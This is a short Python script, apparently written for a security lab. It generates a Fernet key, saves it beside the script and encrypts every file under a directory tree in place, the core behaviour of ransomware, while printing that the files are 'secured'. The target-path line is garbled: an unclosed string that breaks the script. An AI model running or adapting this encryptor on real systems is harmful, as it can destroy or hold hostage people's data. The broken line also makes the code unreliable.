import os
from cryptography.fernet import Fernet

# Function to create an encryption key
def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)

# Function to load the stored encryption key
def load_key():
    return open("secret.key", "rb").read()

# Function to encrypt a file
def encrypt_file(file_path, key):
    cipher = Fernet(key)
    with open(file_path, "rb") as file:
        file_data = file.read()
    encrypted_data = cipher.encrypt(file_data)
    with open(file_path, "wb") as file:
        file.write(encrypted_data)

# Function to encrypt all files in a directory
def encrypt_directory(directory, key):
    for root, dirs, files in os.walk(directory):
        for file in files:
            file_path = os.path.join(root, file)
            encrypt_file(file_path, key)

# Generate and store the encryption key
generate_key()

# Load the encryption key
encryption_key = load_key()

# Encrypt the target directory
encrypt_directory("/home/sec-lab/c;, encryption_key)

print("Encryption complete. Files are now secured.")
